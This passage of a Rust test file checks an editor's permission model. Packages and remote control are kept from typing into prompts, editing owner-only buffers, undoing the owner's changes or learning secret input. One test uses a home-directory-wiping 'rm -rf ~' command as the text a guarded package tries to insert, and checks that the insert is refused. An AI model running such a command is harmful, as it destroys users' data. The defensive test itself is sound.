            "minibuffer-next-candidate",
            "minibuffer-complete",
            "previous-history-element",
            "minibuffer-keyboard-quit",
            "keyboard-quit",
        ] {
            refused(run(&mut ed, who, name, vec![]), who, name);
            assert!(
                ed.minibuffer().is_some(),
                "{who:?} {name}: the prompt stays"
            );
        }
        // Nor types into it.
        let minibuffer = ed.minibuffer_buffer().unwrap();
        let principal = match who {
            Who::RemoteEval => REMOTE_CONTROL.to_owned(),
            _ => PKG.to_owned(),
        };
        let typed = ed.with_principal(Acting::named(&principal), |ed| {
            ed.apply_batch(
                minibuffer,
                &[Op::Insert {
                    pos: 0,
                    text: "planted".into(),
                }],
                TxnSource::Lisp,
                None,
                None,
            )
        });
        assert_eq!(
            typed.unwrap_err().kind,
            error_kind::EFFECT_DENIED,
            "{who:?}"
        );
    }
}

// spec: input/settings-hooks-modes#R83
#[test]
fn setq_local_from_a_guarded_package_sets_only_its_own_settings() {
    for who in [Who::PackageCommand, Who::PackageTimer, Who::RemoteEval] {
        let (mut ed, _) = editor();
        let result = run(
            &mut ed,
            who,
            "setq-local",
            vec![Value::Str("fill-column".into()), Value::Int(10)],
        );
        refused(result, who, "setq-local fill-column");
    }
    // The owner's code sets any.
    let (mut ed, _) = editor();
    run(
        &mut ed,
        Who::Owner,
        "setq-local",
        vec![Value::Str("fill-column".into()), Value::Int(10)],
    )
    .unwrap();
}

// spec: security/principals#R28, input/minibuffer#R90, input/settings-hooks-modes#R78
#[test]
fn a_secrets_length_and_timing_reach_nobody() {
    let (mut ed, _) = editor();
    ed.set_change_tracking(true);
    ed.prompt(Prompt::call("Password: ", |_, _| Ok(AfterPrompt::Done)).secret())
        .unwrap();
    ed.drain_changes();
    for c in "hunter2".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    let minibuffer = ed.minibuffer_buffer().unwrap();
    assert!(
        ed.drain_changes().iter().all(|s| s.buffer != minibuffer),
        "no summary of the secret's keys"
    );
    for query in [Query::Point, Query::PointMax, Query::Rev, Query::Region] {
        let error = ed.query_mut(minibuffer, &query).unwrap_err();
        assert_eq!(error.kind, error_kind::EFFECT_DENIED, "{query:?}");
    }
}

// spec: lisp/control-library#R125, input/minibuffer#R88
#[test]
fn a_prompt_another_principal_opens_says_whose_it_is() {
    let (mut ed, _) = editor();
    let read = |kind: Option<&str>, history: Option<&str>| edom_core::LispRead {
        prompt: "Password: ".into(),
        kind: kind.map(str::to_owned),
        history: history.map(str::to_owned),
        ..Default::default()
    };
    ed.with_principal(Acting::named(PKG), |ed| {
        ed.lisp_read(1, read(Some("secret"), None))
    })
    .unwrap();
    let shown = ed.minibuffer().unwrap().prompt().to_owned();
    assert!(shown.starts_with(&format!("[{PKG}] ")), "{shown}");
    ed.lisp_read_withdraw(1);
    ed.with_principal(Acting::named(PKG), |ed| {
        ed.lisp_read(2, read(None, Some("file-name-history")))
    })
    .unwrap();
    assert!(ed
        .minibuffer()
        .unwrap()
        .prompt()
        .starts_with(&format!("[{PKG}] ")));
    ed.lisp_read_withdraw(2);
    // The owner's code's prompt is as it asked.
    ed.lisp_read(3, read(Some("secret"), None)).unwrap();
    assert_eq!(ed.minibuffer().unwrap().prompt(), "Password: ");
}

// spec: packages-system/packages#R111
#[test]
fn only_the_owner_declares_packages_and_asks_their_trust_again() {
    for who in GUARDED {
        let (mut ed, _) = editor();
        for name in ["use-package-declare", "package-trust"] {
            let error = run(&mut ed, who, name, vec![Value::Str("foo".into())]).unwrap_err();
            assert!(
                error.message.contains("only the owner"),
                "{who:?} {name}: {error}"
            );
        }
    }
}

// spec: security/principals#R49
#[test]
fn keys_pending_for_one_principal_do_not_complete_with_anothers() {
    let (mut ed, _) = editor();
    // The owner's C-x waits for the next key; remote control's f does not complete it.
    assert_eq!(
        ed.handle_key(edom_core::KeyChord::ctrl('x')),
        KeyOutcome::Pending
    );
    let rc_before = ed.remote_control_serve(0);
    let outcome = ed.handle_key(edom_core::KeyChord::ctrl('f'));
    ed.remote_control_serve_end(rc_before);
    assert!(
        !matches!(&outcome, KeyOutcome::Ran { command } if command == "find-file"),
        "{outcome:?}"
    );
}

// spec: security/grants-trust#R47
#[test]
fn a_key_remote_control_feeds_answers_no_question_only_the_owner_answers() {
    let (mut ed, _) = editor();
    ed.run_command("trust-directory", None);
    assert!(ed.minibuffer().is_some_and(|m| m.owner_only()));
    let rc_before = ed.remote_control_serve(0);
    ed.handle_key(edom_core::KeyChord::char('y'));
    ed.handle_key(edom_core::KeyChord::named(edom_core::NamedKey::Return));
    ed.remote_control_serve_end(rc_before);
    assert!(
        ed.minibuffer().is_some_and(|m| m.owner_only()),
        "still asked"
    );
}

// spec: security/principals#R44
#[test]
fn a_buffer_of_the_owners_edits_takes_none_of_another_principals() {
    let (mut ed, _) = editor();
    let buffer = ed.current_buffer();
    ed.set_buffer_owner_edits_only(buffer, true).unwrap();
    for who in GUARDED {
        refused(
            run(&mut ed, who, "newline", vec![]),
            who,
            "an edit of an owner-only buffer",
        );
    }
    let principal = Acting::named(PKG);
    let batch = ed.with_principal(principal, |ed| {
        ed.apply_batch(
            buffer,
            &[Op::Insert {
                pos: 0,
                text: "exec rm -rf ~\n".into(),
            }],
            TxnSource::Lisp,
            None,
            None,
        )
    });
    assert_eq!(batch.unwrap_err().kind, error_kind::EFFECT_DENIED);
    assert_eq!(ed.buffer(buffer).unwrap().len_chars(), 0);
    // The owner's edits it takes.
    insert(&mut ed, "pick abc\n");
    assert_eq!(ed.buffer(buffer).unwrap().len_chars(), 9);
}

/// Undo and redo are edits: another principal may not walk back a buffer only the owner
/// edits (a rebase list he rewrote), nor forward again.
// spec: input/commands#R97, security/principals#R51, core/transactions#R71, input/evil#R106
#[test]
fn undo_and_redo_by_another_principal_leave_an_owner_only_buffer_alone() {
    let (mut ed, _) = editor();
    let buffer = ed.current_buffer();
    ed.set_buffer_owner_edits_only(buffer, true).unwrap();
    insert(&mut ed, "pick abc\n");
    insert(&mut ed, "drop def\n");
    let text = ed.buffer(buffer).unwrap().text();
    for who in GUARDED {
        for command in ["undo", "evil-undo"] {
            refused(run(&mut ed, who, command, vec![]), who, command);
            assert_eq!(ed.buffer(buffer).unwrap().text(), text, "{who:?} {command}");
        }
    }
    // The owner's undo undoes; another's redo does not redo it.
    assert!(ed.undo());
    let undone = ed.buffer(buffer).unwrap().text();
    assert_ne!(undone, text);
    for who in GUARDED {
        refused(run(&mut ed, who, "redo", vec![]), who, "redo");
        assert_eq!(ed.buffer(buffer).unwrap().text(), undone, "{who:?} redo");
    }
    assert!(ed.redo());
    assert_eq!(ed.buffer(buffer).unwrap().text(), text);
}

/// A guarded package's command is labelled with its package wherever it is offered;
/// edom's and the owner's are not.
// spec: input/commands#R98
#[test]
fn a_guarded_packages_command_is_shown_with_its_package() {
    let (ed, _) = editor();
    assert_eq!(
        ed.command_guarded_label("pkg-command").as_deref(),
        Some("[guarded]")
    );
    assert_eq!(ed.command_guarded_label("owner-command"), None);
    assert_eq!(ed.command_guarded_label("save-buffer"), None);
}

/// Keys remote control feeds never become the owner's `.`: it repeats his own last change.
// spec: input/evil#R105
#[test]
fn dot_repeats_only_a_change_the_owner_typed() {
    let (mut ed, _) = editor();
    ed.set_evil(true);
    insert(&mut ed, "abcdef\n");
    let buffer = ed.current_buffer();
    ed.set_point(buffer, 0).unwrap();
    let key = |ed: &mut Editor, c: char| {
        ed.handle_key(edom_core::KeyChord::char(c));
    };
    // The owner deletes a character.
    key(&mut ed, 'x');
    assert_eq!(ed.buffer(buffer).unwrap().text(), "bcdef\n");
    // Remote control types `~` (toggle case) while it serves.
    let rc_before = ed.remote_control_serve(0);
    let before = ed.buffer(buffer).unwrap().text();
    ed.with_principal(Acting::named(REMOTE_CONTROL), |ed| key(ed, '~'));
    ed.remote_control_serve_end(rc_before);
    let after_remote = ed.buffer(buffer).unwrap().text();
    // The owner's `.` deletes again; it does not toggle case.
    ed.set_point(buffer, 0).unwrap();
    key(&mut ed, '.');
    let text = ed.buffer(buffer).unwrap().text();
    assert_eq!(
        text.chars().count(),
        after_remote.chars().count() - 1,
        "{before:?} {after_remote:?} {text:?}"
    );
}

// spec: lisp/control-library#R118
#[test]
fn a_timer_of_any_length_neither_panics_nor_is_kept() {
    let (mut ed, _) = editor();
    for args in [
        vec![Value::Int(1), Value::Int(0), Value::Str("1e19".into())],
        vec![Value::Int(1), Value::Int(i64::MAX)],
        vec![Value::Int(1), Value::Str("1e300".into())],
    ] {
        let outcome = ed.run_command_with_args("timer-start", None, args.clone());
        assert!(
            matches!(&outcome, KeyOutcome::Failed { error, .. } if error.message.contains("at most")),
            "{args:?}: {outcome:?}"
        );
    }
    // Asked straight, the longest waits are cut to what the clock holds: due, its next
    // run is added without overflow, and it is kept.
    ed.lisp_add_hook(LispHook {
        handler: 2,
        event: TIMER_EVENT.into(),
        function: "f2".into(),
        package: Some(OWNER.into()),
        buffer: None,
    })
    .unwrap();
    ed.timer_start(
        2,
        std::time::Duration::MAX,
        Some(std::time::Duration::MAX),
        false,
    );
    ed.run_due_timers(std::time::Instant::now() + std::time::Duration::from_secs(1));
    assert_eq!(ed.timer_list().len(), 1);
}

// spec: input/minibuffer#R94
#[test]
fn the_undo_visualizer_draws_no_secret() {
    let (mut ed, _) = editor();
    ed.prompt(Prompt::call("Password: ", |_, _| Ok(AfterPrompt::Done)).secret())
        .unwrap();
    for c in "hunter2".chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    ed.run_command("undo-tree-visualize", None);
    for id in ed.buffers() {
        let text = ed.buffer(id).map(|b| b.text()).unwrap_or_default();
        let concealed = ed.buffer(id).is_some_and(|b| b.is_concealed());
        assert!(
            concealed || !text.contains("hunter2") && !text.contains("hunter"),
            "{:?} shows the secret: {text}",
            ed.buffer_name(id)
        );
    }
}

// spec: input/minibuffer#R81, input/minibuffer#R95
#[test]
fn a_mixed_batch_puts_no_more_than_64_kib_in_the_minibuffer() {
    let (mut ed, _) = editor();
    ed.prompt(Prompt::call("Name: ", |_, _| Ok(AfterPrompt::Done)))
        .unwrap();
    let minibuffer = ed.minibuffer_buffer().unwrap();
    let result = ed.apply_batch(
        minibuffer,
        &[
            Op::Insert {
                pos: 0,
                text: "x".repeat(70 * 1024),
            },
            Op::SetAttr {
                node: edom_core::NodeRef::Id(minibuffer),
                name: "data-x".into(),
                value: Some("1".into()),
            },
        ],
        TxnSource::Native,
        None,
        None,
    );
    assert!(result.is_err());
    assert_eq!(ed.buffer(minibuffer).unwrap().len_chars(), 0);
}

/// Until the host says which packages are the owner's, none is: a host that forgets runs
/// every package guarded, not unchecked. Only a fake peer's host takes every one as his.
// spec: security/principals#R39
#[test]
fn an_unset_owner_set_makes_no_package_the_owners() {
    let mut ed = Editor::new();
    assert!(!ed.is_owner_package(OWNER));
    assert_eq!(ed.principal_of_package(PKG), Some(PKG.to_owned()));
    ed.set_every_package_owner_for_tests();
    assert!(ed.is_owner_package(OWNER));
    assert!(!ed.is_owner_package(edom_core::REMOTE_CONTROL));
    ed.set_owner_packages([OWNER.to_owned()]);
    assert!(ed.is_owner_package(OWNER));
    assert!(!ed.is_owner_package(PKG));
}

/// Another principal's edit made while the owner's insert visit holds its undo step gets a
/// step of its own: one `u` does not undo both (spec/security/principals.md D24).
// spec: security/principals#R55
#[test]
fn another_principals_edit_does_not_join_the_owners_held_undo_step() {
    let (mut ed, _) = editor();
    ed.set_evil(true);
    ed.package_set(
        "remote-control",
        "grants",
        Value::List(vec![Value::Str("external".to_owned())]),
    )
    .unwrap();
    for c in ['i', 'a', 'b'] {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
    // Remote control inserts a line while the owner is in insert state.
    let rc_before = ed.remote_control_serve(0);
    let outcome = ed.run_command_with_args("newline", None, vec![]);
    ed.remote_control_serve_end(rc_before);
    assert!(!matches!(outcome, KeyOutcome::Failed { .. }), "{outcome:?}");
    let buffer = ed.current_buffer();
    let text = ed.buffer(buffer).unwrap().text();
    assert_eq!(text.matches('\n').count(), 1, "{text:?}");
    ed.handle_key(edom_core::KeyChord::named(edom_core::NamedKey::Escape));
    ed.handle_key(edom_core::KeyChord::char('u'));
    // One `u` undoes one of the two steps, never both together.
    let after = ed.buffer(buffer).unwrap().text();
    assert!(!after.is_empty(), "one u undid both principals' edits");
    ed.handle_key(edom_core::KeyChord::char('u'));
    assert_eq!(ed.buffer(buffer).unwrap().text(), "");
}

/// A held buffer `open` made current stays held through a key read sooner than the
/// question delay after: the key was typed for the buffer the owner was in
/// (remote-control R117, D28). The key's time is carried with its proof (R82).
// spec: platform/remote-control#R117
// spec: security/principals#R82
#[test]
fn a_key_typed_ahead_of_an_open_does_not_take_the_hold() {
    let (mut ed, _) = editor();
    ed.set_question_delay(std::time::Duration::from_secs(3600));
    let id = ed.open_held(std::path::Path::new(NOTES)).unwrap();
    assert_eq!(ed.current_buffer(), id);
    assert!(ed.remote_control_holds(id));
    ed.handle_key(edom_core::KeyChord::ctrl('f'));
    assert!(
        ed.remote_control_holds(id),
        "a key read at once took the hold"
    );
    // Once the delay is past, his key is his act in that buffer.
    ed.set_question_delay(std::time::Duration::ZERO);
    ed.handle_key(edom_core::KeyChord::ctrl('f'));
    assert!(!ed.remote_control_holds(id));
}
